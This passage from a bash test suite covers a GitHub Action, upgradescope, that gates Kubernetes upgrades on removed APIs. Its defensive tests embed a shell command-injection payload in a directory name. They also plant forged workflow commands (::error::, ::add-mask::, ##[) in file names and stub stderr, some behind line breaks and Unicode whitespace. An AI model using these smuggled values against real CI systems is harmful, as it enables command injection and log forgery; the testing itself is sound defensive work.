    awk '/- name: Install upgradescope/ { i = 1 } /- name: Scan manifests/ { i = 0 } i && /GH_TOKEN: \$\{\{ github.token \}\}/ { f = 1 } END { exit !f }' "$yml" &&
    awk '/^  verify-provenance:$/ { on = 1; next } on && /^  [a-z-]+:$/ { on = 0 } on && /^    default: "true"$/ { f = 1 } END { exit !f }' "$yml"; then
    ok "$yml: verify-provenance defaults to true and the install step passes github.token as GH_TOKEN"
  else
    grep -n 'GH_TOKEN\|verify-provenance' "$yml" >"$work/out" || true
    fail "$yml: verify-provenance defaults to true and the install step passes github.token as GH_TOKEN" "$work/out"
  fi
done

# --- scan -------------------------------------------------------------------

run scan "$work/real:"
expect "removed APIs fail the gate with exit 2" 2 "readiness gate failed"
sarif=$(output sarif-file) report=$(output report-json)
case $sarif in "$tmp"/*.sarif) ok "sarif-file output is under RUNNER_TEMP" ;; *) fail "sarif-file output is under RUNNER_TEMP" "$rt/output" ;; esac
jq -e '.runs[0].results | length == 2' "$sarif" >/dev/null &&
  ok "SARIF is complete when the gate fails" || fail "SARIF is complete when the gate fails" "$rt/output"
jq -e '.findings | length == 2' "$report" >/dev/null &&
  ok "report-json output is the JSON report" || fail "report-json output is the JSON report" "$rt/output"
for kv in verdict=blocked score=50 ready=false blockers=2 warnings=0 suppressed=0 new-blockers=2 new-warnings=0; do
  has "output $kv" "$rt/output" "$kv"
done
summary=$(output summary-file)
case $summary in "$tmp"/*.md) ok "summary-file output is under RUNNER_TEMP" ;; *) fail "summary-file output is under RUNNER_TEMP" "$rt/output" ;; esac
cmp -s "$summary" "$rt/summary" && ok "summary-file holds the step summary" || fail "summary-file holds the step summary" "$rt/output"
has "summary has the findings table" "$rt/summary" "| blocker | networking.k8s.io/v1beta1 Ingress removed in 1.22 (1 object) | \`action/testdata/removed/all.yaml:2\` shop/web | migrate to networking.k8s.io/v1 Ingress; networking.k8s.io/v1 is not a rename of the apiVersion: "
has "summary header" "$rt/summary" "### upgradescope: blocked"
has "log lists every blocker with its fix" "$work/out" "batch/v1beta1 CronJob removed in 1.25 (1 object) | \`action/testdata/removed/all.yaml:12\` nightly | migrate to batch/v1 CronJob"
has "blocker annotation with file and line" "$work/out" "::error file=action/testdata/removed/all.yaml,line=2,title=upgradescope blocker (removed-api)::networking.k8s.io/v1beta1 Ingress removed in 1.22 (1 object). Fix: migrate to networking.k8s.io/v1 Ingress"

run scan "$work/real:" INPUT_PATH=action/testdata/clean
expect "clean manifests pass the gate" 0 "### upgradescope: ready"
for kv in verdict=ready score=100 ready=true blockers=0 warnings=0; do has "clean output $kv" "$rt/output" "$kv"; done
has "clean summary is written" "$rt/summary" "No findings."

# Two uses of the action in one job (CI's action job: removed, then clean,
# then checks on removed's files) share RUNNER_TEMP; the second must not
# overwrite the first one's reports.
run scan "$work/real:"
sarif=$(output sarif-file) report=$(output report-json)
same_job=1 run scan "$work/real:" INPUT_PATH=action/testdata/clean
expect "a second scan in the same job runs" 0 "### upgradescope: ready"
[ "$(output sarif-file)" != "$sarif" ] && [ "$(output report-json)" != "$report" ] &&
  ok "each scan in a job writes its own report files" || fail "each scan in a job writes its own report files" "$rt/output"
jq -e '.runs[0].results | length == 2' "$sarif" >/dev/null &&
  ok "a later scan in the job leaves the first sarif-file intact" || fail "a later scan in the job leaves the first sarif-file intact" "$sarif"
jq -e '.findings | length == 2' "$report" >/dev/null &&
  ok "a later scan in the job leaves the first report-json intact" || fail "a later scan in the job leaves the first report-json intact" "$report"

run scan "$work/real:" INPUT_FAIL_ON=never
expect "fail-on never passes with blockers" 0 "### upgradescope: blocked"
# ::error marks the findings that fail the gate; with fail-on never, none.
has "fail-on never annotates a blocker as a warning" "$work/out" "::warning file=action/testdata/removed/all.yaml,line=2,title=upgradescope blocker (removed-api)::"
if grep -q '^::error' "$work/out"; then fail "fail-on never emits no ::error" "$work/out"; else ok "fail-on never emits no ::error"; fi

# --- allow-incomplete ---------------------------------------------------------

# A target one minor past the knowledge base's horizon: no blocker, but
# kb-coverage was not assessed, so the verdict is unknown and the gate
# fails, unless allow-incomplete: true passes --allow-incomplete to the
# gate pass (the JSON and Markdown passes run with --fail-on never, where
# it changes nothing). A spy logs each upgradescope call into $work/calls.
horizon=$("$work/real/upgradescope" version --output json | jq -r .kbHorizon)
past="1.$((${horizon#1.} + 1))"
mkdir -p "$work/spy"
cat >"$work/spy/upgradescope" <<EOF
#!/usr/bin/env bash
echo "upgradescope \$*" >>"$work/calls"
exec "$work/real/upgradescope" "\$@"
EOF
chmod +x "$work/spy/upgradescope"
run scan "$work/spy:" INPUT_PATH=action/testdata/clean INPUT_TARGET="$past"
expect "a target past the KB horizon ($past) fails the gate as unknown" 2 "### upgradescope: unknown"
has "past the horizon sets verdict=unknown" "$rt/output" "verdict=unknown"
hasnt "without allow-incomplete, --allow-incomplete is not passed" "$work/calls" "--allow-incomplete"
run scan "$work/spy:" INPUT_PATH=action/testdata/clean INPUT_TARGET="$past" INPUT_ALLOW_INCOMPLETE=false
expect "allow-incomplete: false still fails an unknown verdict" 2 "### upgradescope: unknown"
hasnt "allow-incomplete: false passes no --allow-incomplete" "$work/calls" "--allow-incomplete"
run scan "$work/spy:" INPUT_PATH=action/testdata/clean INPUT_TARGET="$past" INPUT_ALLOW_INCOMPLETE=true
expect "allow-incomplete: true passes an unknown verdict" 0 "### upgradescope: unknown"
has "allow-incomplete: true is passed through as --allow-incomplete" "$work/calls" "--output sarif --fail-on=blocker --allow-incomplete"
has "allow-incomplete: true keeps verdict=unknown" "$rt/output" "verdict=unknown"
run scan "$work/spy:" INPUT_ALLOW_INCOMPLETE=true
expect "allow-incomplete: true still fails on blockers" 2 "readiness gate failed"

# --- config, baseline and write-baseline -------------------------------------

# An ignore rule per removed API: the gate passes, and the summary says
# why (every finding suppressed, each with its reason and the config file).
run scan "$work/real:" INPUT_CONFIG=action/testdata/ignore-removed.yaml
expect "ignore rules for every blocker pass the gate" 0 "### upgradescope: ready"
for kv in verdict=ready ready=true score=100 blockers=0 suppressed=2 new-blockers=0; do
  has "suppressed output $kv" "$rt/output" "$kv"
done
has "the summary says nothing is left after suppression" "$rt/summary" "No findings left after suppression."
has "the summary counts the suppressed findings" "$rt/summary" "**Suppressed (2).**"
has "the summary gives each suppression's reason and config file" "$rt/summary" "| blocker | networking.k8s.io/v1beta1 Ingress removed in 1.22 (1 object) | \`action/testdata/removed/all.yaml:2\` shop/web | shop's legacy Ingress is replaced before the upgrade (test fixture) | \`action/testdata/ignore-removed.yaml\` |"
if grep -q '^::\(error\|warning\) ' "$work/out"; then fail "suppressed findings are not annotated" "$work/out"; else ok "suppressed findings are not annotated"; fi
# GitHub code scanning ignores a result's suppressions and opens an alert
# for every result, so an accepted finding is not a SARIF result (#375).
jq -e '(.runs[0].results | length == 0) and ([.runs[0].invocations[0].toolExecutionNotifications[].message.text] | any(startswith("2 findings accepted by ignore rules or annotations are not uploaded")))' "$(output sarif-file)" >/dev/null &&
  ok "the SARIF has no result for suppressed findings, only a note that counts them" || fail "the SARIF has no result for suppressed findings, only a note that counts them" "$(output sarif-file)"

# A baseline holding only the CronJob: the Ingress is new and fails the
# gate; the CronJob is marked unchanged, annotated as a warning only.
run scan "$work/real:" INPUT_BASELINE=action/testdata/baseline-cronjob.json
expect "a new blocker against the baseline fails the gate" 2 "readiness gate failed"
for kv in verdict=blocked blockers=2 new-blockers=1 new-warnings=0; do
  has "baseline output $kv" "$rt/output" "$kv"
done
has "the summary counts new and unchanged findings" "$rt/summary" "**Baseline:** 1 new, 1 unchanged. Only new findings fail the gate"
has "the summary marks the new finding" "$rt/summary" "| blocker | **new** | networking.k8s.io/v1beta1 Ingress removed in 1.22"
has "the summary marks the unchanged finding" "$rt/summary" "| blocker | unchanged | batch/v1beta1 CronJob removed in 1.25"
has "the new blocker is an error annotation" "$work/out" "::error file=action/testdata/removed/all.yaml,line=2,title=upgradescope blocker (removed-api)::networking.k8s.io/v1beta1 Ingress"
has "a blocker in the baseline is a warning annotation" "$work/out" "::warning file=action/testdata/removed/all.yaml,line=12,title=upgradescope blocker (removed-api%2C in baseline)::batch/v1beta1 CronJob"

# write-baseline, then that file as the baseline: nothing is new, so the
# gate passes though both blockers (and the blocked verdict) remain.
run scan "$work/real:" INPUT_FAIL_ON=never INPUT_WRITE_BASELINE="$work/baseline.json"
expect "write-baseline runs" 0 "### upgradescope: blocked"
jq -e '.schemaVersion and (.findings | length == 2)' "$work/baseline.json" >/dev/null &&
  ok "write-baseline writes the JSON report" || fail "write-baseline writes the JSON report" "$work/out"
run scan "$work/real:" INPUT_BASELINE="$work/baseline.json"
expect "nothing new against the baseline passes the gate" 0 "**Baseline:** 0 new, 2 unchanged."
for kv in verdict=blocked blockers=2 new-blockers=0; do
  has "rebaselined output $kv" "$rt/output" "$kv"
done
if grep -q '^::error' "$work/out"; then fail "nothing new emits no ::error" "$work/out"; else ok "nothing new emits no ::error"; fi

# baseline and write-baseline naming one file: every pass of the scan
# compares with the old baseline, and the file ends up as the new one.
cp action/testdata/baseline-cronjob.json "$work/rolling.json"
run scan "$work/real:" INPUT_BASELINE="$work/rolling.json" INPUT_WRITE_BASELINE="$work/rolling.json"
expect "a rolling baseline gates on the old one" 2 "**Baseline:** 1 new, 1 unchanged."
has "a rolling baseline's outputs use the old one" "$rt/output" "new-blockers=1"
jq -e '.findings | length == 2' "$work/rolling.json" >/dev/null &&
  ok "a rolling baseline is replaced by this scan's report" || fail "a rolling baseline is replaced by this scan's report" "$work/rolling.json"

# The audit's payload, and a command substitution, as a directory name.
payload="$work/x\" ; echo INJECTED-COMMAND-RAN ; touch $work/pwned ; echo \"\$(touch $work/pwned2)"
mkdir -p "$payload" && cp action/testdata/clean/all.yaml "$payload/"
cp action/testdata/ignore-removed.yaml action/testdata/baseline-cronjob.json "$payload/"
run scan "$work/real:" INPUT_PATH="$payload" INPUT_CONFIG="$payload/ignore-removed.yaml" \
  INPUT_BASELINE="$payload/baseline-cronjob.json" INPUT_WRITE_BASELINE="$payload/new-baseline.json"
expect "an injection payload in path is scanned as a path" 0 "### upgradescope: ready"
[ -f "$payload/new-baseline.json" ] && ok "an injection payload in write-baseline is written as a path" ||
  fail "an injection payload in write-baseline is written as a path" "$work/out"
[ ! -e "$work/pwned" ] && [ ! -e "$work/pwned2" ] && ! grep -qx INJECTED-COMMAND-RAN "$work/out" &&
  ok "the injection payload did not run" || fail "the injection payload did not run" "$work/out"

# A v0.1.x release (what version: latest resolves to if someone moves GitHub's latest back):
# no --output markdown, and JSON in the v0.1.1 Report shape, without
# verdict, filesBase or finding objects. The gate and every output still
# work. STUB_REPORT replaces the jq filter that reshapes the JSON.
mkdir -p "$work/old"
cat >"$work/old/upgradescope" <<EOF
#!/usr/bin/env bash
case "\$*" in
  *"--output markdown"*) echo 'invalid --output "markdown" (want table, json, or sarif)' >&2; exit 1 ;;
  *"--output json"*)
    "$work/real/upgradescope" "\$@" | jq "\${STUB_REPORT:-del(.verdict, .filesBase) | .findings |= map(del(.objects))}" ;;
  *) "$work/real/upgradescope" "\$@" ;;
esac
EOF
chmod +x "$work/old/upgradescope"
run scan "$work/old:"
expect "a v0.1.x upgradescope still gates" 2 "cannot write the step summary"
for kv in verdict=blocked score=50 ready=false blockers=2 warnings=0 suppressed=0 new-blockers=2 new-warnings=0; do
  has "a v0.1.x upgradescope sets output $kv" "$rt/output" "$kv"
done
hasnt "a v0.1.x upgradescope sets no summary-file" "$rt/output" "summary-file="
hasnt "a v0.1.x upgradescope sets no output to null" "$rt/output" "=null"
has "a v0.1.x blocker annotation has no file" "$work/out" "::error title=upgradescope blocker (removed-api)::networking.k8s.io/v1beta1 Ingress removed in 1.22"
run scan "$work/old:" INPUT_PATH=action/testdata/clean
has "a v0.1.x clean scan sets verdict=ready" "$rt/output" "verdict=ready"
# Not ready without a blocker (v0.2's unknown) is neither ready nor blocked.
run scan "$work/old:" INPUT_PATH=action/testdata/clean STUB_REPORT='del(.verdict) | .ready = false'
has "a v0.1.x not-ready report without blockers sets verdict=unknown" "$rt/output" "verdict=unknown"
# Warning findings (the stub's JSON relabels the fixture's blockers) are
# ::error when fail-on warning makes them fail the gate, else ::warning.
run scan "$work/old:" INPUT_FAIL_ON=warning STUB_REPORT='.findings |= map(.severity = "warning")'
has "fail-on warning annotates a warning as an error" "$work/out" "::error file=action/testdata/removed/all.yaml,line=2,title=upgradescope warning (removed-api)::"
run scan "$work/old:" STUB_REPORT='.findings |= map(.severity = "warning")'
has "fail-on blocker annotates a warning as a warning" "$work/out" "::warning file=action/testdata/removed/all.yaml,line=2,title=upgradescope warning (removed-api)::"

# A failing JSON or Markdown pass: its stderr goes into one ::warning, so a
# later stderr line cannot be read as a workflow command.
mkdir -p "$work/noisy"
cat >"$work/noisy/upgradescope" <<EOF
#!/usr/bin/env bash
case "\$*" in
  *"--output sarif"*) "$work/real/upgradescope" "\$@" ;;
  *) printf 'it broke\n::error::forged by stderr\n100%% sure\n' >&2; exit 1 ;;
esac
EOF
chmod +x "$work/noisy/upgradescope"
run scan "$work/noisy:"
expect "a failing JSON pass still gates" 2 "::warning::upgradescope --output json failed, so the outputs and annotations are not set: it broke%0A::error::forged by stderr%0A100%25 sure"
expect "a failing Markdown pass warns" 2 "cannot write the step summary (it predates --output markdown, added after v0.1.1): it broke%0A"
if grep -q '^::error::forged' "$work/out"; then fail "stderr cannot start a workflow command" "$work/out"; else ok "stderr cannot start a workflow command"; fi

# The gate pass's stderr repeats input values (the path, a file name under it)
# and the contents of files a fork PR controls. It reaches the log line by
# line behind a prefix, so none of it can start a workflow command (#197
# AC-05b), and it is printed whatever the exit status.
mkdir -p "$work/loud"
cat >"$work/loud/upgradescope" <<EOF
#!/usr/bin/env bash
case "\$*" in
  *"--output sarif"*)
    printf 'gate says hi\n::error::forged by the gate\n::add-mask::secret\r::warning::cr\n100%% sure\n' >&2
    exec "$work/real/upgradescope" "\$@" ;;
  *) exec "$work/real/upgradescope" "\$@" ;;
esac
EOF
chmod +x "$work/loud/upgradescope"
loud_ok() { # <name>: the gate's stderr is in the log and starts no command
  if grep -qF 'gate says hi' "$work/out" && grep -qF '| ::error::forged by the gate' "$work/out" &&
    grep -qF '%0D::warning::cr' "$work/out" && ! grep -q '^::\(error\|warning\|add-mask\)::\(forged\|secret\|cr\)' "$work/out"; then ok "$1"; else fail "$1" "$work/out"; fi
}
run scan "$work/loud:"
loud_ok "the gate's stderr cannot start a workflow command (gate failed, exit 2)"
run scan "$work/loud:" INPUT_PATH=action/testdata/clean
loud_ok "the gate's stderr cannot start a workflow command (gate passed)"
# A directory name with a line break, holding no manifests: the binary's
# "No Kubernetes manifests found under <path>" repeats the name. Two layers
# keep it from starting a command: the binary writes the line break as \n
# (internal/textsafe), so the message is one line, and run.sh's "| " prefix
# on every line of the binary's stderr would stop even a raw line break.
# The first case is the property, which holds with either layer and fails
# only without both; the second pins the binary's, so losing it is named
# even while run.sh's prefix still covers it.
evil="$work/evil${nl}::warning title=FORGED::y"
mkdir -p "$evil" && echo readme >"$evil/README"
run scan "$work/real:" INPUT_PATH="$evil"
if inert "$work/out" && [ "$code" = 1 ] && grep -qF 'no Kubernetes manifests found' "$work/out" && grep -qF 'title=FORGED::y' "$work/out" &&
  [ "$(grep -c '^::' "$work/out")" = 1 ] && grep -q '^::error::upgradescope scan failed (exit 1)' "$work/out"; then
  ok "a path with a line break cannot start a command through the binary's error"
else
  cat "$work/forged.case" >>"$work/out"
  fail "a path with a line break cannot start a command through the binary's error" "$work/out"
fi
if sameline "$work/out" 'no Kubernetes manifests found' 'evil\n::warning title=FORGED::y'; then
  ok "the binary's error writes a line break in a path as \\n, on one line"
else fail "the binary's error writes a line break in a path as \\n, on one line" "$work/out"; fi
# A file name a fork PR controls, in a malformed manifest.
badname="$work/bad"
mkdir -p "$badname" && printf 'a: [\n' >"$badname/b${nl}::warning title=FORGEDBAD::q.yaml"
run scan "$work/real:" INPUT_PATH="$badname"
if grep -q '^::warning title=FORGEDBAD' "$work/out"; then fail "a file name with a line break cannot start a command through the binary's warning" "$work/out"; else
  ok "a file name with a line break cannot start a command through the binary's warning"; fi
# The same file name in a finding: annotations and the Markdown report
# carry it too, escaped or with the line break turned into a space.
mdname="$work/md"
mkdir -p "$mdname" && cp action/testdata/removed/all.yaml "$mdname/m${nl}::warning title=FORGEDMD::z.yaml"
run scan "$work/real:" INPUT_PATH="$mdname"
if [ "$code" = 2 ] && ! grep -q '^::warning title=FORGEDMD' "$work/out"; then
  ok "a file name with a line break in a finding cannot start a command"
else fail "a file name with a line break in a finding cannot start a command" "$work/out"; fi

# Line breaks followed by whitespace other than space and tab: the runner's
# TrimStart strips all Unicode whitespace before it looks for ::, so a
# pattern for "a line that would start a command" misses some of it, and
# every line of the gate's stderr and of the Markdown report gets the
# prefix instead (#197 AC-05b). The binary also writes the line break as an
# escape now, so these cases check the property (inert: no line the runner
# reads as a command, which holds with either layer) and, for the binary's
# warning, that the escape is there. Each in a skipped file's name, in a
# finding's file name, and in the path input (the binary's error, and
# validate's).
i=0
for label in FF VT NBSP U+3000 U+0085; do
  case $label in
    FF) ws=$'\f' ;;
    VT) ws=$'\v' ;;
    NBSP) ws=$'\xc2\xa0' ;;
    U+3000) ws=$'\xe3\x80\x80' ;;
    U+0085) ws=$'\xc2\x85' ;;
  esac
  i=$((i + 1))
  d="$work/ws$i"
  mkdir -p "$d" && printf 'a: [\n' >"$d/b${nl}${ws}::warning title=FORGED::q.yaml"
  cp action/testdata/removed/all.yaml "$d/m${nl}${ws}::warning title=FORGED::z.yaml"
  run scan "$work/real:" INPUT_PATH="$d"
  if inert "$work/out" && [ "$code" = 2 ] && grep -qF 'skipped' "$work/out" && grep -qF 'title=FORGED::q.yaml' "$work/out"; then
    ok "a line break and $label in a file name cannot start a workflow command"
  else
    cat "$work/forged.case" >>"$work/out"
    fail "a line break and $label in a file name cannot start a workflow command" "$work/out"
  fi
  # The binary's own layer: the skipped file's name, line break and all, is
  # one line of its warning.
  if sameline "$work/out" 'skipped' 'b\n' 'title=FORGED::q.yaml'; then
    ok "a line break and $label in a file name stay on one line of the binary's warning"
  else
    fail "a line break and $label in a file name stay on one line of the binary's warning" "$work/out"
  fi
  p="$work/wsp$i${nl}${ws}::warning title=FORGED::y"
  mkdir -p "$p" && echo readme >"$p/README"
  run scan "$work/real:" INPUT_PATH="$p"
  forged "$work/out" >"$work/forged.case"
  if [ "$code" = 1 ] && grep -qF 'no Kubernetes manifests found' "$work/out" && [ ! -s "$work/forged.case" ]; then
    ok "a line break and $label in the path input cannot start a workflow command"
  else
    cat "$work/forged.case" >>"$work/out"
    fail "a line break and $label in the path input cannot start a workflow command" "$work/out"
  fi
  run install "$work/stub-curl:" INPUT_PATH="does/not/exist${nl}${ws}::warning title=FORGED::y"
  forged "$work/out" >"$work/forged.case"
  if [ "$code" = 1 ] && grep -qF "path 'does/not/exist%0A${ws}::warning" "$work/out" && [ ! -s "$work/forged.case" ]; then
    ok "a line break and $label in a missing path input cannot start a workflow command"
  else
    cat "$work/forged.case" >>"$work/out"
    fail "a line break and $label in a missing path input cannot start a workflow command" "$work/out"
  fi
done

# The runner also reads a legacy command, ##[name], anywhere in a line that
# is not a :: command. So no line that is not a :: annotation may hold a ##[
# at all, wherever in the line a path or file name put it (#197 AC-05b). (A
# :: line is parsed whole as its own command first, so a ##[ in one of its
# values is inert.)
nolegacy() { # <name>: the log has no ##[ outside a :: line
  if grep -v '^::' "$work/out" | grep -qF '##['; then fail "$1" "$work/out"; else ok "$1"; fi
}
mkdir -p "$work/hash1/d##[add-mask]upgradescope" && echo readme >"$work/hash1/d##[add-mask]upgradescope/README"
run scan "$work/real:" INPUT_PATH="$work/hash1/d##[add-mask]upgradescope"
expect "a ##[ in the path input is still reported in the error" 1 "no Kubernetes manifests found under"
nolegacy "a ##[ in the path input cannot start a legacy command through the binary's error"
mkdir -p "$work/hash2" && printf 'a: [\n' >"$work/hash2/x##[warning title=FORGED]y.yaml"
run scan "$work/real:" INPUT_PATH="$work/hash2"
expect "a ##[ in a malformed file's name is still reported" 1 "skipped"
nolegacy "a ##[ in a skipped file's name cannot start a legacy command"
mkdir -p "$work/hash3" && cp action/testdata/removed/all.yaml "$work/hash3/m##[error title=MD]z.yaml"
run scan "$work/real:" INPUT_PATH="$work/hash3"
expect "a finding in a ##[ file is still in the Markdown report" 2 "### upgradescope: blocked"
nolegacy "a ##[ in a finding's file name cannot start a legacy command through the Markdown report"
has "the Markdown report in the step summary is unchanged" "$rt/summary" '##[error title=MD]'
# An echo of a value outside the gate's stderr: the latest release's tag
# from the redirect, when it is not a version.
run install "$work/stub-curl:" INPUT_VERSION=latest STUB_LATEST='x##[add-mask]y'
has "the unresolvable release is still reported" "$work/out" "cannot resolve the latest release (got '"
nolegacy "a ##[ in a release URL cannot start a legacy command"

mkdir -p "$work/broken"
printf '#!/bin/sh\necho "load knowledge base: boom" >&2\nexit 1\n' >"$work/broken/upgradescope"
chmod +x "$work/broken/upgradescope"
run scan "$work/broken:"
expect "a scan error is exit 1" 1 "load knowledge base: boom"
has "a scan error is in the summary" "$rt/summary" "upgradescope: scan failed (exit 1)"
# sarif-file means a complete SARIF (exit 0 or 2); after a scan error the
# file is empty, and an upload step guarded on sarif-file != '' must skip
# it, not fail with "Invalid SARIF" (#197 AC-02b).
hasnt "a scan error sets no sarif-file" "$rt/output" "sarif-file="
run scan "$work/real:" INPUT_PATH=action/testdata/clean
[ -s "$(output sarif-file)" ] && jq -e '.runs' "$(output sarif-file)" >/dev/null &&
  ok "a passing gate sets sarif-file to a complete SARIF" || fail "a passing gate sets sarif-file to a complete SARIF" "$rt/output"
run scan "$work/real:" INPUT_PATH=action/testdata/clean INPUT_CONFIG=action/testdata/baseline-cronjob.json
[ "$code" != 0 ] && [ -z "$(output sarif-file)" ] &&
  ok "a config that cannot load sets no sarif-file" || fail "a config that cannot load sets no sarif-file" "$work/out"

# Every run above: whatever the inputs, file names and binary printed, the
# only workflow commands in the log are run.sh's own.
if [ -s "$work/forged" ]; then fail "no run's log holds a workflow command run.sh did not write" "$work/forged"; else
  ok "no run's log holds a workflow command run.sh did not write"; fi

pass=$(grep -c '^ok' "$work/results" || true)
fail=$(grep -c '^FAIL' "$work/results" || true)
echo "action_test: $pass passed, $fail failed"
[ "$fail" -eq 0 ] && [ "$pass" -gt 0 ]
